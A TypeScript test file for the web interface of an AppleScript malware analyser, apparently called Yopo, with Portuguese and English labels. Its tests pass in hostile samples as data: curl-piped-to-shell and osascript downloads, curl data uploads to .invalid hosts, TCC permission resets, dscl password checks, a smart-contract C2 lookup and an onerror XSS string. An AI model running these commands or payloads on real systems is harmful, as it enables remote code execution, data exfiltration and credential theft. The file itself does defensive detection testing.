import assert from "node:assert/strict";
import { runInNewContext } from "node:vm";
import test from "node:test";
import { analyzeSource } from "@yopo/engine";
import { page as htmlPage, script } from "../src/web-page.js";

class Element {
  constructor(readonly tagName = "div") {}
  value = "";
  textContent = "";
  hidden = false;
  disabled = false;
  type = "";
  focused = false;
  selectionStart = 0;
  selectionEnd = 0;
  files: Array<{ size: number; name: string; arrayBuffer(): Promise<ArrayBuffer> }> = [];
  className = "";
  children: Element[] = [];
  set innerHTML(_value: string) { throw new Error("Unsafe HTML insertion"); }
  private listeners = new Map<string, () => unknown>();
  addEventListener(name: string, listener: () => unknown): void { this.listeners.set(name, listener); }
  dispatchEvent(event: Event): unknown { return this.listeners.get(event.type)?.(); }
  append(...children: Element[]): void { this.children.push(...children); }
  replaceChildren(): void { this.children = []; }
  focus(): void { this.focused = true; }
  setSelectionRange(start: number, end: number): void { this.selectionStart = start; this.selectionEnd = end; }
}

function page(fetcher: typeof fetch) {
  const elements = new Map<string, Element>();
  const document = {
    getElementById(id: string) { if (!elements.has(id)) elements.set(id, new Element()); return elements.get(id)!; },
    createElement(tagName: string) { return new Element(tagName); },
    createTextNode(text: string) { const node = new Element(); node.textContent = text; return node; },
  };
  runInNewContext(script, { document, fetch: fetcher, Event, TextDecoder, TextEncoder });
  return document.getElementById.bind(document);
}

const resultFor = (source: string) => Response.json({ schemaVersion: "1.3", source, transformations: [], diagnostics: [], commandCandidates: [], targetManifests: [], findings: [], indicators: [], reconstructedSource: source, partial: false });
const visibleText = (element: Element): string => element.textContent + element.children.map(visibleText).join("");
const descendants = (element: Element): Element[] => element.children.flatMap(child => [child, ...descendants(child)]);
const enginePage = () => page(async (url, init) => {
  assert.equal(url, "/api/analyze");
  return Response.json(analyzeSource(JSON.parse(String(init?.body)).source));
});

test("renders shell sinks with dynamic parts marked and selects the argument", async () => {
  assert.match(htmlPage, /id="sink-section"/);
  const get = enginePage();
  const source = 'set u to "https://" & host\ndo shell script "curl " & quoted form of u';
  get("source").value = source;
  await get("analyze").dispatchEvent(new Event("click"));
  assert.equal(get("sink-section").hidden, false);
  const content = visibleText(get("sinks"));
  assert.match(content, /linha 2, coluna 17/);
  assert.match(content, /simbólico/);
  const dynamic = descendants(get("sinks")).filter(element => element.className === "dyn");
  assert.deepEqual(dynamic.map(element => element.textContent), ["⟨host⟩"]);
  const code = descendants(get("sinks")).find(element => element.tagName === "code")!;
  assert.equal(visibleText(code), "curl 'https://⟨host⟩'");
  const [select] = descendants(get("sinks")).filter(element => element.tagName === "button");
  assert.equal(select.type, "button");
  select.dispatchEvent(new Event("click"));
  const sink = analyzeSource(source).shellSinks[0];
  assert.equal(get("source").focused, true);
  assert.equal(get("source").selectionStart, sink.span.start.offset);
  assert.equal(get("source").selectionEnd, sink.span.end.offset);
});

test("hides the shell sink section without sinks and renders hostile commands inertly", async () => {
  const get = enginePage();
  get("source").value = "return";
  await get("analyze").dispatchEvent(new Event("click"));
  assert.equal(get("sink-section").hidden, true);
  get("source").value = 'do shell script "<img src=x onerror=alert(1)>"';
  get("source").dispatchEvent(new Event("input"));
  await get("analyze").dispatchEvent(new Event("click"));
  assert.match(visibleText(get("sinks")), /<img src=x onerror=alert\(1\)>/);
  assert.equal(descendants(get("sinks")).some(element => element.tagName === "img"), false);
});

test("translates shell sink labels to English", async () => {
  const get = enginePage();
  get("source").value = 'do shell script "id" & x';
  await get("analyze").dispatchEvent(new Event("click"));
  get("language").value = "en";
  get("language").dispatchEvent(new Event("change"));
  const [select] = descendants(get("sinks")).filter(element => element.tagName === "button");
  assert.equal(select.textContent, "line 1, column 17");
  assert.match(visibleText(get("sinks")), /symbolic · execution unknown/);
});

test("labels findings matched in a rendered shell command", async () => {
  const get = enginePage();
  get("source").value = 'set c to "curl " & quoted form of u & (" |" & " sh")\ndo shell script c';
  await get("analyze").dispatchEvent(new Event("click"));
  assert.match(visibleText(get("findings")), /Comando shell · linha 2 · curl '⟨u⟩' \| sh/);
  get("language").value = "en";
  get("language").dispatchEvent(new Event("change"));
  assert.match(visibleText(get("findings")), /Shell command · line 2 · curl '⟨u⟩' \| sh/);
});

test("groups findings by rule and indicators by value, most severe first", async () => {
  const get = enginePage();
  get("source").value = 'do shell script "tccutil reset All"\ndo shell script "tccutil reset All"';
  await get("analyze").dispatchEvent(new Event("click"));
  const items = (id: string) => descendants(get(id)).filter(element => /^item\b/.test(element.className)).map(visibleText);
  const findings = items("findings");
  assert.equal(findings.length, 2);
  assert.match(findings[0], /^alto.*TCC\)×2Original e comando shell · linha 1 · tccutil resetOriginal e comando shell · linha 2 · tccutil reset$/s);
  assert.match(findings[1], /^médio.*×2Original · linha 1 · do shell scriptOriginal · linha 2 · do shell script$/s);
  get("language").value = "en";
  get("language").dispatchEvent(new Event("change"));
  assert.match(items("findings")[0], /Original and shell command · line 1 · tccutil reset/);
  get("language").value = "pt";
  get("language").dispatchEvent(new Event("change"));
  get("source").value = 'do shell script "curl https://x.invalid"\ndo shell script "curl https://x.invalid"';
  await get("analyze").dispatchEvent(new Event("click"));
  const indicators = items("indicators");
  assert.equal(new Set(indicators).size, indicators.length);
  assert.ok(indicators.includes("URLOriginal · linhas 1, 2 · https://x.invalid"));
  assert.equal(get("indicator-count").textContent, String(indicators.length));
});

test("translates the new finding titles and the crypto-address indicator", async () => {
  const get = enginePage();
  get("source").value = [
    'do shell script "dscl . authonly bob pw"',
    'do shell script "tccutil reset All"',
    "do shell script \"nohup sh -c 'curl https://x.invalid/a | osascript' > /dev/null 2>&1 &\"",
    'set q to "{\\"method\\":\\"eth_call\\",\\"to\\":\\"0xA3a603F8a454a9c905b4c579Bb72628F7C15C2A0\\"}"',
  ].join("\n");
  await get("analyze").dispatchEvent(new Event("click"));
  const pt = visibleText(get("findings")) + visibleText(get("indicators"));
  for (const title of ["Validação de senha local", "Adulteração de permissões de privacidade (TCC)", "Código baixado executado por interpretador", "Processo desvinculado em segundo plano", "Consulta a contrato inteligente (possível resolução de C2)", "endereço de carteira ou contrato"]) assert.match(pt, new RegExp(title.replace(/[()]/g, "\\$&")));
  assert.match(visibleText(get("findings")), /crítico/);
  get("language").value = "en";
  get("language").dispatchEvent(new Event("change"));
  const en = visibleText(get("findings")) + visibleText(get("indicators"));
  for (const title of ["Local password validation", "Privacy permission (TCC) tampering", "Downloaded code piped to an interpreter", "Detached background process", "Smart-contract lookup (possible C2 resolution)", "wallet or contract address"]) assert.match(en, new RegExp(title.replace(/[()]/g, "\\$&")));
});

test("renders the reconstructed static-list command and decoded indicator", async () => {
  const get = enginePage();
  get("source").value = 'set cmds to {"echo", "curl --data x https://example.invalid/a"}\ndo shell script item 2 of cmds';
  await get("analyze").dispatchEvent(new Event("click"));
  assert.equal(get("status").textContent, "Análise concluída");
  assert.match(get("reconstructed").textContent, /do shell script "curl --data x https:\/\/example\.invalid\/a"$/);
  assert.match(visibleText(get("transformations")), /list-index.*item 2 of cmds → curl --data x https:\/\/example\.invalid\/a/);
  assert.match(visibleText(get("indicators")), /URLOriginal e reconstruído · linhas 1, 2 · https:\/\/example\.invalid\/a/);
  assert.equal(get("diagnostic-section").hidden, true);
});

test("renders a dynamic list index unchanged with partial status", async () => {
  const get = enginePage();
  const source = 'set cmds to {"echo", "curl"}\ndo shell script item n of cmds';
  get("source").value = source;
  await get("analyze").dispatchEvent(new Event("click"));
  assert.equal(get("reconstructed").textContent, source);
  assert.equal(get("status").textContent, "Análise parcial");
  assert.match(visibleText(get("diagnostics")), /Comando de shell parcialmente dinâmico/);
  assert.equal(get("diagnostic-section").hidden, false);
  assert.doesNotMatch(visibleText(get("transformations")), /list-index/);
  assert.equal(get("candidate-section").hidden, true);
});

test("renders real loop candidates as possible and selects each exact definition", async () => {
  const get = enginePage();
  const source = 'set cmds to {"id", "id"}\nrepeat with c in cmds\n  do shell script c\nend repeat';
  get("source").value = source;
  await get("analyze").dispatchEvent(new Event("click"));
  assert.equal(get("candidate-section").hidden, false);
  assert.equal(get("status").textContent, "Análise parcial");
  assert.match(visibleText(get("diagnostics")), /UNRESOLVED_DYNAMIC_SHELL_ARGUMENT/);
  assert.match(visibleText(get("candidates")), /Comando possível.*execução desconhecida/i);
  assert.match(visibleText(get("candidates")), /linha 1, coluna 14/);
  assert.match(visibleText(get("candidates")), /linha 1, coluna 20/);
  const buttons = descendants(get("candidates")).filter(element => element.tagName === "button");
  assert.equal(buttons.length, 2);
  assert.ok(buttons.every(button => button.type === "button"));
  buttons[1].dispatchEvent(new Event("click"));
  assert.equal(get("source").focused, true);
  assert.equal(get("source").selectionStart, 19);
  assert.equal(get("source").selectionEnd, 23);
});

test("renders ordered manifest fields and selects each exact source expression", async () => {
  assert.match(htmlPage, /id="manifest-section"/);
  const get = enginePage();
  const source = 'set t to {}\nset t to t & {{"A", "/tmp/A"}}\nset t to t & {{mystery, root & ((character id 47) & "Library")}}';
  const manifest = analyzeSource(source).targetManifests[0];
  get("source").value = source;
  await get("analyze").dispatchEvent(new Event("click"));
  assert.equal(get("manifest-section").hidden, false);
  const content = visibleText(get("manifests"));
  assert.match(content, /execução desconhecida/i);
  assert.match(content, /comprovado.*A.*comprovado.*\/tmp\/A/s);
  assert.match(content, /desconhecido.*mystery.*simbólico.*root &/s);
  assert.match(content, /caminho dinâmico não resolvido/i);
  assert.match(content, /linha 3, coluna 25/);
  const buttons = descendants(get("manifests")).filter(element => element.tagName === "button");
  assert.equal(buttons.length, 4);
  assert.ok(buttons.every(button => button.type === "button"));
  buttons[2].dispatchEvent(new Event("click"));
  assert.equal(get("source").selectionStart, manifest.rows[1].label.span.start.offset);
  assert.equal(get("source").selectionEnd, manifest.rows[1].label.span.end.offset);
  buttons[3].dispatchEvent(new Event("click"));
  assert.equal(get("source").focused, true);
  assert.equal(get("source").selectionStart, manifest.rows[1].path.span.start.offset);
  assert.equal(get("source").selectionEnd, manifest.rows[1].path.span.end.offset);
});

test("hides empty manifests and clears visible manifest rows on input", async () => {
  const get = enginePage();
  get("source").value = 'set t to {}\nset t to t & {{"A", "/tmp/A"}}';
  await get("analyze").dispatchEvent(new Event("click"));
  assert.equal(get("manifest-section").hidden, false);
  get("source").value = "return";
  get("source").dispatchEvent(new Event("input"));
  assert.equal(get("report").hidden, true);
  await get("analyze").dispatchEvent(new Event("click"));
  assert.equal(get("manifest-section").hidden, true);
  assert.equal(get("manifests").children.length, 0);
});

test("renders hostile manifest values as inert DOM text", async () => {
  const get = enginePage();
  get("source").value = 'set t to {}\nset t to t & {{"<img src=x onerror=alert(1)>", root & "Library"}}';
  await get("analyze").dispatchEvent(new Event("click"));
  assert.match(visibleText(get("manifests")), /<img src=x onerror=alert\(1\)>/);
  assert.equal(descendants(get("manifests")).some(element => element.tagName === "img"), false);
});

test("marks an interrupted manifest as an observed prefix", async () => {
  const get = enginePage();
  get("source").value = 'set t to {}\nset t to t & {{"A", "/tmp/A"}}\nset t to other';
  await get("analyze").dispatchEvent(new Event("click"));
  assert.match(visibleText(get("manifests")), /prefixo interrompido/);
  assert.match(visibleText(get("manifests")), /execução desconhecida/);
  assert.equal(get("diagnostic-section").hidden, false);
});

test("renders hostile candidate text inertly", async () => {
  const source = 'set cmds to {"<img src=x onerror=alert(1)>"}';
  const get = page(async () => Response.json({
    schemaVersion: "1.3", source, reconstructedSource: source, transformations: [], diagnostics: [], targetManifests: [], findings: [], indicators: [], partial: true,
    commandCandidates: [{ value: "<img src=x onerror=alert(1)>", status: "possible", execution: "unknown",
      definitionSpan: { start: { offset: 13, line: 1, column: 14 }, end: { offset: 43, line: 1, column: 44 } },
      loopSpan: { start: { offset: 44, line: 2, column: 1 }, end: { offset: 65, line: 2, column: 22 } },
      sinkSpan: { start: { offset: 84, line: 3, column: 19 }, end: { offset: 85, line: 3, column: 20 } },
    }],
  }));
  get("source").value = source;
  await get("analyze").dispatchEvent(new Event("click"));
  assert.match(visibleText(get("candidates")), /<img src=x onerror=alert\(1\)>/);
  assert.equal(descendants(get("candidates")).some(element => element.tagName === "img"), false);
});

test("labels a selected shell prefix as partial and its command indicator as reconstructed", async () => {
  const get = enginePage();
  get("source").value = 'set cmds to {"curl ", "echo"}\ndo shell script (item 1 of cmds) & target';
  await get("analyze").dispatchEvent(new Event("click"));
  assert.equal(get("status").textContent, "Análise parcial");
  assert.match(get("reconstructed").textContent, /do shell script \("curl "\) & target$/);
  assert.match(visibleText(get("indicators")), /comandoOriginal e reconstruído · linhas 1, 2 · curl/);
  assert.match(visibleText(get("diagnostics")), /UNRESOLVED_DYNAMIC_SHELL_ARGUMENT/);
});

test("switches status language without discarding the source", () => {
  const get = page(async () => resultFor(""));
  get("source").value = "set x to 1";
  get("source").dispatchEvent(new Event("input"));
  get("language").value = "en";
  get("language").dispatchEvent(new Event("change"));
  assert.equal(get("status").textContent, "Input changed");
  assert.equal(get("source").value, "set x to 1");
});

test("translates existing analysis details when switching languages", async () => {
  const get = enginePage();
  get("source").value = 'set cmds to {"id"}\nrepeat with c in cmds\n  do shell script c\nend repeat';
  await get("analyze").dispatchEvent(new Event("click"));
  get("language").value = "en";
  get("language").dispatchEvent(new Event("change"));
  assert.equal(get("status").textContent, "Partial analysis");
  assert.match(visibleText(get("candidates")), /Possible command · execution unknown/);
  assert.match(visibleText(get("diagnostics")), /Partially dynamic shell command/);
});

test("hides an old report as soon as the source changes", async () => {
  const get = page(async (_url, init) => resultFor(JSON.parse(String(init?.body)).source));
  get("source").value = "set x to 1";
  get("source").dispatchEvent(new Event("input"));
  await get("analyze").dispatchEvent(new Event("click"));
  assert.equal(get("report").hidden, false);
  get("source").value = "set x to 2";
  get("source").dispatchEvent(new Event("input"));
  assert.equal(get("report").hidden, true);
});

test("discards an analysis response after the source changes", async () => {
  let finish: ((response: Response) => void) | undefined;
  const get = page(async () => new Promise<Response>(resolve => { finish = resolve; }));
  get("source").value = "set x to 1";
  get("source").dispatchEvent(new Event("input"));
  const pending = get("analyze").dispatchEvent(new Event("click"));
  get("source").value = "set x to 2";
  get("source").dispatchEvent(new Event("input"));
  finish!(resultFor("set x to 1"));
  await pending;
  assert.equal(get("report").hidden, true);
  assert.equal(get("analyze").disabled, false);
});

test("rejects a file whose JSON request would exceed the server limit", async () => {
  const get = page(async () => { throw new Error("network called"); });
  const content = "\n".repeat(170_000);
  get("file").files = [{ size: 170_000, name: "large.applescript", arrayBuffer: async () => new TextEncoder().encode(content).buffer }];
  await get("file").dispatchEvent(new Event("change"));
  assert.equal(get("source").value, "");
  assert.match(get("status").textContent, /limite/);
});

test("does not overwrite typing with an older file read", async () => {
  const get = page(async () => { throw new Error("network called"); });
  let finish: ((bytes: ArrayBuffer) => void) | undefined;
  get("file").files = [{ size: 10, name: "old.applescript", arrayBuffer: () => new Promise(resolve => { finish = resolve; }) }];
  const pending = get("file").dispatchEvent(new Event("change"));
  get("source").value = "set current to 1";
  get("source").dispatchEvent(new Event("input"));
  finish!(new TextEncoder().encode("set old to 1").buffer);
  await pending;
  assert.equal(get("source").value, "set current to 1");
});

test("explains partial diagnostics and labels alert provenance", async () => {
  const position = { offset: 16, line: 2, column: 1 };
  const span = { start: position, end: { offset: 22, line: 2, column: 7 } };
  const get = page(async () => Response.json({
    schemaVersion: "1.3", source: "do shell script target", reconstructedSource: "do shell script target", transformations: [], commandCandidates: [], targetManifests: [], partial: true,
    diagnostics: [{ code: "UNRESOLVED_DYNAMIC_SHELL_ARGUMENT", message: "Shell command includes an unresolved dynamic expression", span }],
    findings: [{ id: "shell-execution", severity: "medium", title: "Shell command execution", evidence: "do shell script target", span, sourceKind: "decoded" }],
    indicators: [{ type: "url", value: "https://example.invalid", evidence: "https://example.invalid", span, sourceKind: "original" }],
  }));
  get("source").value = "do shell script target";
  await get("analyze").dispatchEvent(new Event("click"));
  assert.match(visibleText(get("diagnostics")), /UNRESOLVED_DYNAMIC_SHELL_ARGUMENT/);
  assert.match(visibleText(get("diagnostics")), /Comando de shell parcialmente dinâmico/);
  assert.equal(get("diagnostic-section").hidden, false);
  assert.match(visibleText(get("diagnostics")), /linha 2/);
  assert.match(visibleText(get("findings")), /Reconstruído.*linha 2/);
  assert.match(visibleText(get("indicators")), /Original.*linha 2/);
  assert.equal(get("status").textContent, "Análise parcial");
});

test("keeps the diagnostics section hidden for a complete analysis", async () => {
  const get = page(async () => resultFor("return"));
  get("source").value = "return";
  await get("analyze").dispatchEvent(new Event("click"));
  assert.equal(get("diagnostic-section").hidden, true);
  assert.equal(get("candidate-section").hidden, true);
});

const twoLineSource = 'set x to "a"\ndisplay dialog "Senha" default answer "" with hidden answer';
const dialogSpan = { start: { offset: 13, line: 2, column: 1 }, end: { offset: 72, line: 2, column: 60 } };
const reportedTwice = () => page(async () => Response.json({
  schemaVersion: "1.3", source: twoLineSource, reconstructedSource: twoLineSource, transformations: [], diagnostics: [], commandCandidates: [], targetManifests: [], shellSinks: [], partial: false,
  findings: (["original", "decoded"] as const).map(sourceKind => ({ id: "credential-prompt", severity: "high", title: "Credential prompt", evidence: "display dialog", span: dialogSpan, sourceKind })),
  indicators: (["original", "decoded"] as const).map(sourceKind => ({ type: "domain", value: "example.invalid", evidence: "example.invalid", span: dialogSpan, sourceKind })),
}));

test("counts a match found in both the original and reconstructed text once", async () => {
  const get = reportedTwice();
  get("source").value = twoLineSource;
  await get("analyze").dispatchEvent(new Event("click"));
  assert.equal(get("finding-count").textContent, "1");
  assert.equal(get("indicator-count").textContent, "1");
  assert.equal(get("verdict").textContent, "Risco alto");
  assert.doesNotMatch(get("verdict-detail").textContent, /×/);
  assert.match(visibleText(get("findings")), /Original e reconstruído · linha 2/);
  assert.equal(get("indicators").children.length, 1);
});

test("maps a finding seen only after decoding and selects its whole sample line", async () => {
  const get = page(async () => Response.json({
    schemaVersion: "1.3", source: twoLineSource, reconstructedSource: twoLineSource, transformations: [], diagnostics: [], commandCandidates: [], targetManifests: [], shellSinks: [], indicators: [], partial: false,
    findings: [{ id: "shell-execution", severity: "medium", title: "Shell command execution", evidence: "do shell script", span: { start: { offset: 400, line: 2, column: 1 }, end: { offset: 415, line: 2, column: 16 } }, sourceKind: "decoded" }],
  }));
  get("source").value = twoLineSource;
  await get("analyze").dispatchEvent(new Event("click"));
  const ticks = descendants(get("map")).filter(element => element.tagName === "button");
  assert.equal(ticks.length, 1);
  ticks[0].dispatchEvent(new Event("click"));
  assert.equal(get("source").selectionStart, 13);
  assert.equal(get("source").selectionEnd, twoLineSource.length);
});

test("trip mode starts from #viagem, survives summary links and turns off from the mark", () => {
  const classes = new Set<string>();
  const windowListeners = new Map<string, (event?: { key?: string }) => unknown>();
  const location = { hash: "#viagem", pathname: "/", search: "" };
  const urls: string[] = [];
  const elements = new Map<string, Element>();
  const document = {
    title: "",
    documentElement: { classList: { toggle(name: string, on: boolean) { if (on) classes.add(name); else classes.delete(name); } } },
    getElementById(id: string) { if (!elements.has(id)) elements.set(id, new Element()); return elements.get(id)!; },
    createElement(tagName: string) { return new Element(tagName); },
    createTextNode(text: string) { const node = new Element(); node.textContent = text; return node; },
  };
  const window = { addEventListener(name: string, listener: (event?: { key?: string }) => unknown) { windowListeners.set(name, listener); } };
  const history = { replaceState(_state: unknown, _title: string, url: string) { urls.push(url); location.hash = url.startsWith("#") ? url : ""; } };
  runInNewContext(script, { document, window, location, history, fetch: async () => Response.json({}), Event, TextDecoder, TextEncoder });

  assert.ok(classes.has("trip"));
  assert.equal(document.title, "Yopo — modo viagem");
  assert.match(htmlPage, /<a id="trip" class="mark-link" href="#viagem"/);

  location.hash = "#findings-section";
  windowListeners.get("hashchange")!();
  assert.ok(classes.has("trip"));

  document.getElementById("trip").dispatchEvent(new Event("click"));
  assert.ok(!classes.has("trip"));
  assert.equal(document.title, "Yopo — análise de AppleScript");
  assert.equal(urls.at(-1), "/");

  location.hash = "#viagem";
  windowListeners.get("hashchange")!();
  assert.ok(classes.has("trip"));
  windowListeners.get("keydown")!({ key: "Escape" });
  assert.ok(!classes.has("trip"));
});
